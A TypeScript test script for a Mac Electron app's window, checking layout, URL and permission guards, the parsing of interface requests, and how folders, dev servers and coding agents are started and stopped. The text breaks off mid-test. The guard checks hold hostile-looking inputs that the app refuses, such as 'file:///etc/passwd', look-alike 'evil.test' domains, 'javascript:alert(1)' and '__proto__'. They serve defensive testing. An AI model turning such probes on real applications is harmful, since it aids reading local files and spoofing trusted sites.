/**
 * Proof for the Mac app's window: where things go, what one open folder does, and what each view may do.
 *
 * The other parts of the app are stand-ins here, so this checks only the window's own code. The last part runs the
 * real main.ts in Electron and is skipped when Electron isn't installed.
 *
 * Run: npx tsx scripts/mac-window-proof.ts
 */
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import path from "node:path";
import { pathToFileURL } from "node:url";
import { _electron } from "playwright";
import { Problem } from "../packages/connect/src/problem";
import {
  appMayVisit, appOpens, appPermission, canvasMayVisit, canvasOpens, canvasPopupMayVisit, fromInterface,
  onThisComputer, opensOutside, question, readAsk, studioOrigins,
} from "../packages/mac/src/guard";
import { layout, onScreen, panelHeight } from "../packages/mac/src/layout";
import { agentStep } from "../packages/mac/src/agents";
import { localAddresses } from "../packages/mac/src/dev-server";
import { readFolder } from "../packages/mac/src/folder";
import { ENDING, Session, type Ports, type Running, type Screen } from "../packages/mac/src/session";
import { Store } from "../packages/mac/src/store";
import { BAR, NOTICE, PANEL, type AgentId, type Asks, type Found } from "../packages/mac/src/shared";
import { ownScreen } from "./fixtures/screen";

const root = path.join(__dirname, "..");
const mac = path.join(root, "packages", "mac");
const pause = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));

async function until(what: string, check: () => unknown, ms = 8000) {
  const end = Date.now() + ms;
  while (!await check()) {
    if (Date.now() > end) throw new Error(`Timed out waiting for ${what}.`);
    await pause(30);
  }
}

function passed(what: string) {
  console.log(`  ok  ${what}`);
}

// ---- Where things go ------------------------------------------------------------------------------------------------------------

function layoutChecks() {
  const size = { width: 1200, height: 800 };
  const panel = { open: false, tab: "agent" as const, height: 300 };
  const plain = layout(size, { place: "app", notice: null, panel, app: { step: "open" } });
  assert.deepEqual(plain.middle, { x: 0, y: BAR, width: 1200, height: 800 - BAR });
  assert.deepEqual(plain.ui, { x: 0, y: 0, ...size });
  assert.deepEqual([plain.app, plain.canvas], [true, false]);
  const full = layout(size, { place: "app", notice: "Something.", panel: { ...panel, open: true }, app: { step: "open" } });
  assert.deepEqual(full.middle, { x: 0, y: BAR + NOTICE, width: 1200, height: 800 - BAR - NOTICE - 300 });
  assert.equal(layout(size, { place: "app", notice: null, panel, app: { step: "starting" } }).app, false);
  const canvas = layout(size, { place: "canvas", notice: null, panel, app: { step: "open" } });
  assert.deepEqual([canvas.app, canvas.canvas], [false, true]);
  for (const place of ["app", "canvas"] as const) {
    const during = layout(size, { setup: { step: "ready" }, place, notice: null, panel, app: { step: "open" } });
    assert.deepEqual([during.app, during.canvas], [false, false], "Setup has the whole window.");
  }
  assert.equal(panelHeight(800, null, 5000), 800 - BAR - PANEL.rest);
  assert.equal(panelHeight(800, null, 10), PANEL.min);
  assert.equal(panelHeight(300, null, 300), PANEL.min);

  // The app keeps most of even the smallest window.
  const small = { width: 800, height: 520 };
  assert.ok(layout(small, { place: "app", notice: null, panel: { ...panel, open: true, height: PANEL.start }, app: { step: "open" } }).middle.height >= 320);
  // At 200% everything the interface draws is twice as tall, and what the app keeps is not.
  const large = layout(size, { place: "app", notice: "Something.", panel: { ...panel, open: true, height: 5000 }, app: { step: "open" }, zoom: 2 });
  assert.equal(large.middle.y, 2 * (BAR + NOTICE));
  assert.equal(large.middle.height, PANEL.rest);
  const tight = layout(small, { place: "app", notice: null, panel: { ...panel, open: true }, app: { step: "open" }, zoom: 2 });
  assert.equal(small.height - tight.middle.y - tight.middle.height, 2 * PANEL.min);

  const screens = [{ x: 0, y: 0, width: 1440, height: 900 }];
  assert.deepEqual(onScreen({ x: 100, y: 50, width: 1000, height: 700 }, screens), { x: 100, y: 50, width: 1000, height: 700 });
  assert.deepEqual(onScreen({ x: 3000, y: 50, width: 1000, height: 700 }, screens), { width: 1000, height: 700 });
  assert.deepEqual(onScreen({ x: 100, y: -400, width: 1000, height: 700 }, screens), { width: 1000, height: 700 });
  assert.deepEqual(onScreen(undefined, screens), { width: 1280, height: 820 });
  passed("layout and remembered bounds");
}

// ---- Rules ----------------------------------------------------------------------------------------------------------------------

function ruleChecks() {
  const studio = studioOrigins(undefined, true);
  assert.deepEqual(studio, ["https://studio-os.io", "https://www.studio-os.io"]);
  assert.deepEqual(studioOrigins(undefined, false), studio);
  assert.deepEqual(studioOrigins("http://localhost:4000", true), studio);
  assert.deepEqual(studioOrigins("http://localhost:4000/x", false), ["http://localhost:4000"]);
  assert.deepEqual(studioOrigins("file:///x", false), studio);

  for (const allowed of ["https://studio-os.io/a", "https://www.studio-os.io", "https://accounts.google.com/o", "https://github.com/login", "https://x.convex.site/api/auth/signin/github"]) {
    assert.ok(canvasMayVisit(allowed, studio), allowed);
  }
  for (const refused of ["http://studio-os.io", "https://studio-os.io.evil.test", "https://evil.test/?https://github.com", "https://x.convex.site/other", "file:///etc/passwd", "http://127.0.0.1:4000/", "not an address"]) {
    assert.ok(!canvasMayVisit(refused, studio), refused);
  }
  assert.ok(canvasOpens("http://127.0.0.1:47000/") && canvasOpens("https://github.com/x"));
  assert.ok(!canvasOpens("http://127.0.0.1/") && !canvasOpens("http://localhost:47000/") && !canvasOpens("https://studio-os.io/") && !canvasOpens("https://evil.test/"));
  assert.ok(canvasPopupMayVisit("https://studio-os.io/api/auth/github/callback", studio) && !canvasPopupMayVisit("https://evil.test/", studio));

  const own = "http://localhost:3000/";
  assert.equal(appOpens({ url: "http://localhost:3000/b", disposition: "foreground-tab" }, own), "window");
  assert.equal(appOpens({ url: "https://login.test/", disposition: "new-window" }, own), "window");
  assert.equal(appOpens({ url: "about:blank", disposition: "new-window" }, own), "window");
  assert.equal(appOpens({ url: "https://docs.test/", disposition: "foreground-tab" }, own), "outside");
  assert.equal(appOpens({ url: "mailto:a@b.test", disposition: "foreground-tab" }, own), "outside");
  assert.equal(appOpens({ url: "file:///etc/passwd", disposition: "new-window" }, own), "nothing");
  assert.ok(appMayVisit("https://login.test/") && !appMayVisit("file:///x") && !appMayVisit("studio-app://ui/index.html") && !appMayVisit("mailto:a@b.test"));
  assert.ok(opensOutside("https://a.test") && !opensOutside("file:///x") && !opensOutside("vscode://x") && !opensOutside("javascript:alert(1)"));
  assert.ok(["http://localhost:1", "http://127.0.0.1", "https://[::1]:2", "https://app.localhost"].every(onThisComputer));
  assert.ok(!["https://localhost.evil.test", "https://192.168.1.2", "https://127.evil.test"].some(onThisComputer));

  assert.deepEqual(appPermission("fullscreen"), []);
  assert.deepEqual(appPermission("media", ["video", "audio"]), ["camera", "microphone"]);
  assert.equal(appPermission("media", []), null);
  for (const refused of ["midiSysex", "clipboard-read", "openExternal", "display-capture", "serial", "toString"]) assert.equal(appPermission(refused), null, refused);
  assert.equal(question(["camera", "microphone"]), "Let your app use your camera and microphone?");

  assert.ok(fromInterface("studio-app://ui/index.html") && !fromInterface("studio-app://other/index.html") && !fromInterface("http://ui/index.html"));
  for (const [name, args] of [["quit", []], ["__proto__", []], ["goTo", ["nowhere"]], ["useAgent", ["sh"]], ["type", ["other", "x"]], ["type", ["agent", 5]],
    ["size", ["agent", 0, 10]], ["size", ["agent", 80, 1.5]], ["panel", [{ open: "yes" }]], ["panel", [{ extra: 1 }]], ["useAddress", ["x".repeat(3000)]], ["openRecent", [{}]]] as const) {
    assert.equal(readAsk(name, args), null, `${name} ${JSON.stringify(args).slice(0, 40)}`);
  }
  assert.equal(readAsk("run", "no list"), null);
  const calls: unknown[] = [];
  readAsk("size", ["app", 80, 24])!({ size: (...args: unknown[]) => calls.push(args) } as Partial<Asks> as Asks);
  assert.deepEqual(calls, [["app", 80, 24]]);
  passed("navigation, windows, permissions and what the interface may ask");
}

// ---- One open folder ------------------------------------------------------------------------------------------------------------

type FakeTerminal = Running & { running: boolean; quietFor: number; text: string; say(text: string): void; end(): void };

function fakes() {
  const log: string[] = [];
  const output: Array<[string, string | null]> = [];
  const facts = { owed: "nothing" as "nothing" | "asked" | "working", listening: false, found: ["claude"] as AgentId[], answers: true, ideas: null as string | null, loadFails: false, left: null as { agent: string; builder: string } | null, stopFails: false,
    apps: [] as Found[], commands: {} as Record<string, string | null>, broken: new Set<string>(), gone: new Set<string>() };
  const terminals: Array<FakeTerminal & { command: string[]; cwd: string }> = [];
  const screens: Array<Screen & { crash(): void; fail(): void }> = [];
  let address: Promise<string | null> = Promise.resolve("http://localhost:3000/");
  let gate: Promise<unknown> = Promise.resolve();
  let searching: Promise<unknown> = Promise.resolve();
  let loading: Promise<unknown> = Promise.resolve();

  function terminal(name: string, command: string[] = [], cwd = "") {
    const text: Array<(text: string) => void> = [];
    const ends: Array<(code: number) => void> = [];
    const made = {
      command, cwd, text: "", running: true, quietFor: 0,
      onText: (listener: (text: string) => void) => { text.push(listener); return () => {}; },
      onEnd: (listener: (code: number) => void) => { ends.push(listener); return () => {}; },
      write: (typed: string) => { log.push(`${name} typed ${typed}`); },
      resize: (columns: number, rows: number) => { log.push(`${name} sized ${columns}x${rows}`); },
      say(said: string) { this.text += said; text.forEach((listener) => listener(said)); },
      end() { if (!this.running) return; this.running = false; ends.forEach((listener) => listener(0)); },
      async stop() { await pause(5); log.push(`${name} stopped`); this.end(); },
    };
    terminals.push(made);
    return made;
  }

  const kept: Ports["store"]["kept"] = { recent: [], agent: null, trusted: {}, panel: PANEL.start, addresses: {}, welcomed: true };
  const ports: Ports = {
    home: "/home/someone",
    studio: "https://studio-os.io",
    cli: "/app/studio-os.cjs",
    store: { kept, change: (part) => { Object.assign(kept, part); } },
    agents: {
      claude: { name: "Claude Code", program: "claude", get: "https://a.test" },
      codex: { name: "Codex", program: "codex", get: "https://b.test" },
      cursor: { name: "Cursor", program: "cursor-agent", get: "https://c.test" },
    },
    readFolder: (folder) => {
      if (facts.broken.has(folder) || facts.gone.has(folder)) throw new Problem("That folder can’t be used.");
      const command = folder in facts.commands ? facts.commands[folder] : folder.endsWith("static") ? null : "npm run dev";
      return {
        path: folder, name: path.basename(folder), root: folder.endsWith("plain") ? null : path.dirname(folder), project: `mac${path.basename(folder)}`,
        run: command ? { command, shell: command.split(" "), scripts: [["dev", "x"]], plan: { run: `plan of ${command}` } } : null,
      };
    },
    findApps: async () => { log.push("find apps"); await searching; return facts.apps; },
    exists: (folder) => !facts.gone.has(folder),
    startApp: (folder) => ({ terminal: terminal(`app:${folder.name}`), address }),
    answers: async () => facts.answers,
    createTerminal: ({ command, cwd }) => terminal("agent", command, cwd),
    findAgents: async () => { log.push("find"); return facts.found; },
    agentCommand: (agent, { command, project }) => [agent, command, project],
    // The real rules, on a clock that runs eight times as fast.
    agentStep: (facts) => agentStep({ ...facts, quietFor: facts.quietFor * 8 }),
    installCommand: (home) => `${home}/.studio-os/bin/studio-os`,
    agentFiles: (_home, project) => ({ key: "key", save: () => { log.push(`key ${project}`); }, farewell: (text) => { log.push(`for the agent: ${text}`); } }),
    recoverFolder: async (root) => { log.push(`look in ${root}`); return facts.left; },
    localAddresses,
    serveWindow: async ({ project, root: repo }) => {
      await gate;
      log.push(`served ${project} ${repo}`);
      let closed!: () => void;
      const done = new Promise<void>((resolve) => { closed = resolve; });
      return {
        open: async () => { throw new Error("The Mac app loads its own page."); },
        appAt: (url) => { log.push(`own ${url}`); },
        closed: done.then(async () => { await pause(20); log.push(`files back ${project}`); }),
        stop: () => { if (facts.stopFails) throw new Error("ENOTEMPTY"); log.push(`stop ${project}`); closed(); },
        ideas: Promise.resolve(facts.ideas),
        agent: () => facts.owed,
        listening: () => facts.listening,
      };
    },
    openScreen: (project) => {
      let events = { unloaded: () => {}, crashed: () => {} };
      const screen = {
        engine: { pages: () => [], on: () => undefined, newCDPSession: async () => { throw new Error("No page."); }, close: async () => {}, end: () => { log.push(`end ${project}`); } } as Screen["engine"],
        ready: async () => {},
        show: async (url: string) => { await loading; if (facts.loadFails) throw new Error("ERR_CONNECTION_REFUSED"); log.push(`open ${url}`); },
        reload: () => { log.push("reload"); },
        closeWindows: () => {},
        listen: (next: typeof events) => { events = next; },
        destroy: () => { log.push(`destroy ${project}`); },
        crash: () => events.crashed(),
        fail: () => events.unloaded(),
      };
      screens.push(screen);
      return screen;
    },
    output: (tab, text) => { output.push([tab, text]); },
    changed: () => {},
  };
  const session = new Session(ports);
  return {
    session, ports, kept, log, output, facts, terminals, screens,
    set address(next: Promise<string | null>) { address = next; },
    set gate(next: Promise<unknown>) { gate = next; },
    set searching(next: Promise<unknown>) { searching = next; },
    set loading(next: Promise<unknown>) { loading = next; },
    app: () => session.shown().app,
    agent: () => session.shown().agent,
    panel: () => session.shown().panel,
    of: (name: string) => terminals.filter((each) => (name === "agent" ? each.command.length : !each.command.length)),
  };
}

async function openOne(folder = "/code/shop") {
  const fake = fakes();
  await fake.session.openFolder(folder);
  fake.session.run();
  await until("the app", () => fake.app().step === "open");
  return fake;
}

async function sessionChecks() {
  {
    const fake = fakes();
    await fake.session.openFolder("/code/shop");
    assert.equal(fake.app().step, "ask");
    assert.equal(fake.terminals.length, 0, "Nothing runs before the person says so.");
    fake.session.run();
    await until("the app", () => fake.app().step === "open");
    assert.deepEqual(fake.log, ["look in /code", "served macshop /code", "key macshop", "own http://localhost:3000/", "open http://localhost:3000/"]);
    assert.deepEqual(fake.kept.trusted, { "/code/shop": "plan of npm run dev" });
    assert.equal(fake.kept.recent[0]?.folder, "/code/shop");
    fake.of("app")[0]!.say("ready");
    assert.deepEqual(fake.output.at(-1), ["app", "ready"]);
    assert.deepEqual(fake.session.held(), [{ tab: "agent", text: "" }, { tab: "app", text: "ready" }]);
    fake.session.size("agent", 90, 20);
    await fake.session.closeApp();
    assert.equal(fake.app().step, "none");
    passed("folder to screen, asking first");

    await fake.session.openFolder("/code/shop");
    await until("the app again", () => fake.app().step === "open");
    passed("a trusted folder runs at once");
    await fake.session.end();
  }

  {
    const fake = await openOne();
    fake.facts.owed = "asked";
    await until("the choice", () => fake.agent().step === "choose" && fake.panel().open);
    assert.equal(fake.of("agent").length, 0);
    await until("the search", () => { const agent = fake.agent(); return agent.step === "choose" && !agent.looking; });
    fake.session.useAgent("claude");
    await until("the agent", () => fake.of("agent").length === 1);
    assert.deepEqual(fake.of("agent")[0]!.command, ["claude", "/home/someone/.studio-os/bin/studio-os", "macshop"]);
    assert.equal(fake.of("agent")[0]!.cwd, "/code", "The agent starts at the repo's root.");
    assert.ok(!fake.log.some((line) => line.startsWith("agent typed")), "Studio never types into the agent.");
    await until("working", () => fake.agent().step === "working");
    await pause(1100);
    assert.equal(fake.panel().open, true, "The agent hasn't reached Studio yet, and may have a question first.");
    fake.facts.owed = "working";
    await until("the panel to close", () => !fake.panel().open);
    fake.of("agent")[0]!.quietFor = 5000;
    await until("needs you", () => fake.agent().step === "needs-you");
    assert.equal(fake.panel().open, true);
    fake.session.panel({ open: false });
    await pause(1100);
    assert.equal(fake.panel().open, false, "It opens once for each time the agent needs the person.");
    fake.session.panel({ open: true });
    fake.session.type("agent", "y");
    fake.of("agent")[0]!.quietFor = 0;
    await until("working again", () => fake.agent().step === "working");
    assert.equal(fake.panel().open, true, "The person opened it, so it stays.");
    fake.session.panel({ open: false });
    fake.of("agent")[0]!.end();
    await until("stopped", () => fake.agent().step === "stopped");
    assert.equal(fake.panel().open, true, "What it said last is what the person needs to see.");
    await pause(1100);
    assert.equal(fake.of("agent").length, 1, "A stopped agent is not started again by itself.");
    fake.session.startAgent();
    await until("started again", () => fake.of("agent").length === 2);
    assert.equal(fake.log.filter((line) => line === "find").length, 1, "Agents are looked for once.");

    fake.log.length = 0;
    await fake.session.closeApp();
    assert.deepEqual(fake.log.slice(0, 3), ["stop macshop", "end macshop", "files back macshop"]);
    assert.deepEqual(fake.log.slice(3, -1).sort(), ["agent stopped", "agent stopped", "app:shop stopped"]);
    assert.equal(fake.log.at(-1), "destroy macshop", "The view goes last.");
    passed("the agent: chosen, started, shown when needed, and ended after the files are back");
  }

  {
    const fake = await openOne();
    fake.kept.agent = "codex";
    fake.facts.owed = "asked";
    await until("the choice", () => fake.agent().step === "choose");
    assert.equal(fake.of("agent").length, 0, "An agent that isn't installed is not started.");
    fake.facts.owed = "nothing";
    await until("no choice", () => fake.agent().step === "none");
    fake.facts.found = ["codex"];
    fake.session.lookForAgents();
    fake.facts.owed = "asked";
    await until("codex", () => fake.of("agent").length === 1);
    await until("working", () => fake.agent().step === "working");
    assert.equal(fake.panel().open, false);
    await fake.session.end();
    passed("a missing agent asks again, an installed one starts by itself");
  }

  {
    const fake = fakes();
    let arrive!: () => void;
    fake.gate = new Promise<void>((resolve) => { arrive = resolve; });
    await fake.session.openFolder("/code/first");
    fake.session.run();
    await pause(20);
    fake.kept.trusted["/code/second"] = "plan of npm run dev";
    const second = fake.session.openFolder("/code/second");
    await pause(20);
    arrive();
    await second;
    await until("the second app", () => fake.app().step === "open");
    assert.equal((fake.app() as { folder: string }).folder, "/code/second");
    assert.ok(!fake.log.includes("key macfirst") && !fake.log.includes("own http://localhost:3000/stale"));
    assert.ok(fake.log.indexOf("stop macfirst") < fake.log.indexOf("served macsecond /code"), "The first is released before the second is served.");
    assert.ok(fake.log.includes("app:first stopped") && fake.log.includes("end macfirst"));
    await fake.session.end();
    passed("a second folder opened while the first is starting");
  }

  {
    const fake = fakes();
    let arrive!: (address: string) => void;
    fake.address = new Promise((resolve) => { arrive = resolve; });
    await fake.session.openFolder("/code/shop");
    fake.session.run();
    await fake.session.closeApp();
    arrive("http://localhost:3000/");
    await pause(30);
    assert.equal(fake.app().step, "none");
    assert.equal(fake.screens.length, 0);
    assert.ok(fake.log.includes("app:shop stopped"));
    passed("an address that comes after the folder was closed");
  }

  {
    const fake = fakes();
    let arrive!: (address: string) => void;
    fake.address = new Promise((resolve) => { arrive = resolve; });
    await fake.session.openFolder("/code/shop");
    fake.session.run();
    fake.of("app")[0]!.end();
    assert.equal(fake.app().step, "starting", "It may still say where the app already runs.");
    arrive("http://localhost:3000/");
    await until("the app that was running", () => fake.app().step === "open");
    await fake.session.end();
    passed("an app that was already running");
  }

  {
    const fake = await openOne();
    const app = fake.of("app")[0]!;
    app.say(`\u001b[31mError: nothing to serve\u001b[0m\n${"    at load (node:internal/modules:1:1)\n".repeat(12)}\n`);
    app.end();
    const problem = fake.app();
    assert.ok(problem.step === "problem" && problem.title === "Your app stopped" && problem.detail === "Error: nothing to serve");
    fake.session.tryAgain();
    await until("the app again", () => fake.app().step === "open" && fake.of("app").length === 2);
    assert.equal(fake.screens.length, 1, "The engine stays.");
    fake.screens[0]!.fail();
    assert.equal(fake.app().step, "problem");
    fake.session.tryAgain();
    assert.equal(fake.app().step, "open");
    assert.equal(fake.log.at(-1), "reload");
    fake.log.length = 0;
    fake.screens[0]!.crash();
    assert.equal(fake.app().step, "problem");
    await until("the end", () => fake.log.includes("destroy macshop"));
    assert.ok(fake.log.indexOf("files back macshop") < fake.log.indexOf("app:shop stopped"));
    fake.session.tryAgain();
    await until("a fresh start", () => fake.app().step === "open" && fake.screens.length === 2);
    await fake.session.end();
    passed("an app that stops, a page that doesn't load and a view that crashes");
  }

  {
    const fake = fakes();
    fake.facts.answers = false;
    await fake.session.openFolder("/code/static");
    assert.equal(fake.app().step, "address");
    assert.equal((fake.app() as { ran: string | null }).ran, null, "Nothing ran here.");
    await fake.session.useAddress("nope://x");
    assert.ok((fake.app() as { wrong?: string }).wrong?.includes("doesn’t look like"));
    await fake.session.useAddress("localhost:8080");
    assert.ok((fake.app() as { wrong?: string }).wrong?.includes("Nothing answered"));
    fake.facts.answers = true;
    fake.facts.ideas = "Ideas need Git here.";
    await fake.session.useAddress("localhost:8080");
    await until("the notice", () => fake.session.shown().notice === "Ideas need Git here.");
    assert.equal(fake.app().step, "open");
    assert.equal(fake.kept.addresses["/code/static"], "http://localhost:8080/");
    await fake.session.closeApp();
    await fake.session.openFolder("/code/static");
    await until("the kept address", () => fake.app().step === "open");
    await fake.session.end();
    passed("no command to run, a remembered address, and why ideas can't work");
  }

  {
    const fake = fakes();
    fake.facts.loadFails = true;
    await fake.session.openFolder("/code/plain");
    fake.session.run();
    await until("the problem", () => fake.app().step === "problem");
    assert.equal((fake.app() as { title: string }).title, "That page didn’t load");
    fake.facts.loadFails = false;
    fake.session.tryAgain();
    await until("the app", () => fake.app().step === "open");
    await until("the notice", () => fake.session.shown().notice?.includes("Run git init in this folder, then open it again."));
    assert.ok(fake.log.includes("served macplain undefined"), "No ideas without a repo.");
    await fake.session.end();
    passed("a page that fails the first time, and a folder without Git");
  }

  {
    const fake = fakes();
    fake.facts.left = { agent: "Studio put a.css back.", builder: "Your files are back." };
    await fake.session.openFolder("/code/shop");
    assert.deepEqual([fake.app().step, fake.session.shown().notice, fake.log], ["ask", "Your files are back.", ["look in /code", "for the agent: Studio put a.css back."]],
      "An idea left by a crash goes back before the app has to start.");
    passed("what a crash left goes back first");
  }

  {
    const fake = fakes();
    let found!: (address: string) => void;
    fake.address = new Promise((resolve) => { found = resolve; });
    await fake.session.openFolder("/code/shop");
    fake.session.run();
    fake.of("app")[0]!.say("Local: http://localhost:3000/\n");
    found("http://localhost:3000/");
    await until("the app", () => fake.app().step === "open");
    fake.screens[0]!.fail();
    fake.session.tryAgain();
    assert.equal(fake.log.at(-1), "reload");
    fake.screens[0]!.fail();
    fake.of("app")[0]!.say("Restarting\nLocal: http://localhost:3001/\n");
    fake.session.tryAgain();
    await until("the new address", () => fake.log.at(-1) === "open http://localhost:3001/" && fake.app().step === "open");
    await fake.session.end();
    passed("an app that moves to another port");
  }

  {
    const fake = await openOne();
    fake.facts.stopFails = true;
    await fake.session.closeApp();
    assert.ok(!fake.of("app")[0]!.running, "Whatever goes wrong with the files, nothing keeps running.");
    fake.facts.stopFails = false;
    fake.session.openRecent("/code/shop");
    await until("the app again", () => fake.app().step === "open");
    await fake.session.end();
    passed("an ending that fails doesn't jam the next opening");
  }

  {
    const fake = fakes();
    let arrive!: (address: string) => void;
    fake.address = new Promise((resolve) => { arrive = resolve; });
    const read = fake.ports.readFolder;
    fake.ports.readFolder = (folder) => ({ ...read(folder), run: { command: "npm install, then npm run dev", shell: ["/bin/sh", "-c", "npm install && npm run dev"], scripts: [], plan: { run: "r", install: "i" } } });
    let ran: string[] = [];
    const start = fake.ports.startApp;
    fake.ports.startApp = (folder) => { ran = folder.run!.shell; return start(folder); };
    await fake.session.openFolder("/code/shop");
    fake.session.run();
    const installing = () => (fake.app() as { installing?: boolean }).installing;
    assert.equal(installing(), true);
    // What runs says when installing is over, between the two.
    const said = execFileSync("/bin/sh", ["-c", ran[2]!.replace("npm install", "true").replace("npm run dev", "echo started")], { encoding: "utf8" }).split("\n");
    assert.deepEqual([said.length, said[1]], [3, "started"]);
    fake.of("app")[0]!.say("added 12 packages\r\n");
    assert.equal(installing(), true);
    fake.of("app")[0]!.say(`${said[0]}\r\n`);
    assert.equal(fake.app().step, "starting");
    assert.equal(installing(), undefined);
    arrive("http://localhost:3000/");
    await until("the app", () => fake.app().step === "open");
    await fake.session.end();
    passed("installing first, and then starting");
  }

  {
    const fake = await openOne();
    Object.assign(ENDING, { starting: 100, files: 100, terminals: 100 });
    fake.of("app")[0]!.stop = () => new Promise<void>(() => {});
    const before = Date.now();
    await fake.session.end();
    assert.ok(Date.now() - before < 1000, "An ending never hangs.");
    fake.session.forgetRecent("/code/shop");
    fake.session.openRecent("/code/shop");
    assert.equal(fake.app().step, "none", "Only a folder that was opened before can be opened by name.");
    passed("an ending that can't hang");
  }
}

// ---- The first run --------------------------------------------------------------------------------------------------------------

const app = (folder: string, command: string | null = "npm run dev"): Found => ({ folder, name: path.basename(folder), command });

type Fake = ReturnType<typeof fakes>;

const setup = (fake: Fake) => fake.session.shown().setup;
const step = (fake: Fake) => setup(fake)?.step ?? null;

function choosing(fake: Fake) {
  const now = setup(fake);
  assert.ok(now?.step === "app", `not choosing an app, but at ${now?.step}`);
  return now;
}

/** Someone who has never run Studio, with these apps on their computer. */
async function newcomer(apps = [app("/code/shop"), app("/code/blog")], prepare: (fake: Fake) => void = () => {}) {
  const fake = fakes();
  delete fake.kept.welcomed;
  fake.facts.apps = apps;
  prepare(fake);
  fake.session.wake();
  await pause(5);
  return fake;
}

async function atAgent(prepare?: (fake: Fake) => void) {
  const fake = await newcomer(undefined, prepare);
  fake.session.startApp();
  await until("the app to be on its way", () => fake.of("app").length === 1);
  return fake;
}

/** The setup's last step. The agent runs and hasn't been heard from, and the app's page loads until `arrive`. */
async function atReady(prepare?: (fake: Fake) => void) {
  let arrive!: () => void;
  const fake = await atAgent((each) => {
    prepare?.(each);
    each.loading = new Promise<void>((resolve) => { arrive = resolve; });
  });
  fake.session.useAgent("claude");
  await until("the agent", () => fake.of("agent").length === 1);
  return Object.assign(fake, { arrive });
}

async function agentWaitsForItsFolder() {
  const fake = await atAgent((each) => { each.facts.ideas = "The .studio-os folder in this repo holds a link to another place."; });
  fake.session.useAgent("claude");
  await finished(fake);
  await pause(50);
  assert.equal(fake.of("agent").length, 0, "An agent that may change files there never starts beside a folder that isn’t Studio’s own.");
  assert.match(fake.session.shown().notice ?? "", /holds a link/);
  fake.session.startAgent();
  await pause(20);
  assert.equal(fake.of("agent").length, 0);
  await fake.session.quit();
  passed("setup: no agent beside a folder Studio won’t use");
}

async function finished(fake: Fake) {
  await until("the end of setup", () => setup(fake) === null, 2000);
  assert.equal(fake.kept.welcomed, true);
}

async function setupChecks() {
  await agentWaitsForItsFolder();
  {
    let arrive!: () => void;
    const fake = await newcomer(undefined, (each) => { each.searching = new Promise<void>((resolve) => { arrive = resolve; }); });
    assert.deepEqual(setup(fake), { step: "app", apps: [], looking: true, chosen: null }, "The greeting and the first question are one screen.");
    assert.deepEqual(fake.log, ["find apps", "find"], "Both searches begin before anything is asked.");
    // Outside its own step an ask does nothing.
    fake.session.startApp();
    fake.session.chooseApp("/code/blog");
    fake.session.useAgent("claude");
    fake.session.skipAgent();
    fake.session.back();
    fake.session.startAgent();
    fake.session.goTo("canvas");
    fake.session.panel({ open: true });
    assert.deepEqual([step(fake), fake.kept.agent, fake.session.shown().place, fake.panel().open], ["app", null, "app", false]);
    arrive();
    await until("the apps", () => !choosing(fake).looking);
    assert.equal(choosing(fake).chosen, "/code/shop");
    fake.session.chooseApp("/code/elsewhere");
    assert.equal(choosing(fake).chosen, "/code/shop", "Only what is on the screen can be chosen.");
    fake.session.chooseApp("/code/blog");
    assert.equal(choosing(fake).chosen, "/code/blog");
    assert.equal(fake.terminals.length, 0);
    assert.deepEqual(fake.kept.trusted, {});
    passed("setup: greets, looks by itself and asks nothing early");
  }

  {
    let arrive!: () => void;
    const fake = await newcomer([app("/code/shop"), app("/code/old")], (each) => {
      each.kept.recent = [{ folder: "/code/old", name: "old" }, { folder: "/code/lost", name: "lost" }];
      each.facts.gone.add("/code/lost");
      each.searching = new Promise<void>((resolve) => { arrive = resolve; });
    });
    assert.deepEqual([choosing(fake).apps, choosing(fake).chosen], [[app("/code/old")], "/code/old"]);
    fake.session.choose("/code/mine");
    assert.equal(choosing(fake).chosen, "/code/mine");
    assert.equal(fake.terminals.length, 0, "A folder from the dialog is chosen, not opened.");
    arrive();
    await until("the apps", () => !choosing(fake).looking);
    assert.deepEqual(choosing(fake).apps.map((each) => each.folder), ["/code/mine", "/code/old", "/code/shop"]);
    assert.equal(choosing(fake).chosen, "/code/mine", "What arrives late changes no choice.");

    fake.facts.broken.add("/code/bad");
    fake.session.choose("/code/bad");
    assert.deepEqual([choosing(fake).wrong, choosing(fake).chosen, choosing(fake).apps.length], ["That folder can’t be used.", "/code/mine", 3]);
    fake.session.chooseApp("/code/shop");
    assert.equal(choosing(fake).wrong, undefined);
    fake.kept.recent = [{ folder: "/code/old", name: "old" }];
    fake.session.openRecent("/code/old");
    assert.deepEqual([choosing(fake).chosen, fake.terminals.length], ["/code/old", 0], "Open Recent chooses, too.");
    passed("setup: recent folders first, the person's own choice kept, and a folder that can't be used");
  }

  {
    const fake = await newcomer();
    fake.facts.commands["/code/shop"] = "npm run start";
    fake.session.startApp();
    assert.deepEqual([choosing(fake).apps[0]!.command, fake.terminals.length, fake.kept.trusted], ["npm run start", 0, {}], "A command nobody has seen never runs.");
    assert.ok(choosing(fake).wrong);
    fake.facts.broken.add("/code/shop");
    fake.session.startApp();
    assert.equal(choosing(fake).wrong, "That folder can’t be used.");
    fake.facts.broken.clear();
    fake.session.startApp();
    fake.session.startApp();
    assert.equal(step(fake), "agent");
    await until("the app", () => fake.app().step === "open");
    assert.equal(fake.of("app").length, 1, "Two clicks start it once.");
    assert.deepEqual(fake.kept.trusted, { "/code/shop": "plan of npm run start" });
    assert.equal(fake.kept.welcomed, undefined);
    await fake.session.quit();
    passed("setup: the command on the screen is the one that runs, once");
  }

  {
    const fake = await atAgent();
    await until("the app", () => fake.app().step === "open");
    assert.deepEqual(setup(fake), { step: "agent", found: ["claude"], looking: false });
    assert.equal(fake.of("agent").length, 0);
    fake.session.useAgent("claude");
    fake.session.useAgent("claude");
    assert.equal(step(fake), "done", "There is an app to go to, so nothing holds them up.");
    fake.session.back();
    assert.equal(step(fake), "done");
    await until("the agent, unasked", () => fake.of("agent").length === 1);
    await until("starting", () => fake.agent().step === "working");
    assert.deepEqual(fake.agent(), { step: "working", agent: "claude", starting: true });
    await finished(fake);
    assert.equal(fake.panel().open, false, "The app has the window while the agent connects beside it.");
    const agent = fake.of("agent")[0]!;
    agent.quietFor = 5000;
    await until("needs you", () => fake.agent().step === "needs-you" && fake.panel().open);
    fake.session.type("agent", "y");
    agent.quietFor = 0;
    await until("starting again", () => fake.agent().step === "working");
    await pause(600);
    assert.deepEqual([fake.agent().step, fake.panel().open], ["working", true], "It may still have a question.");
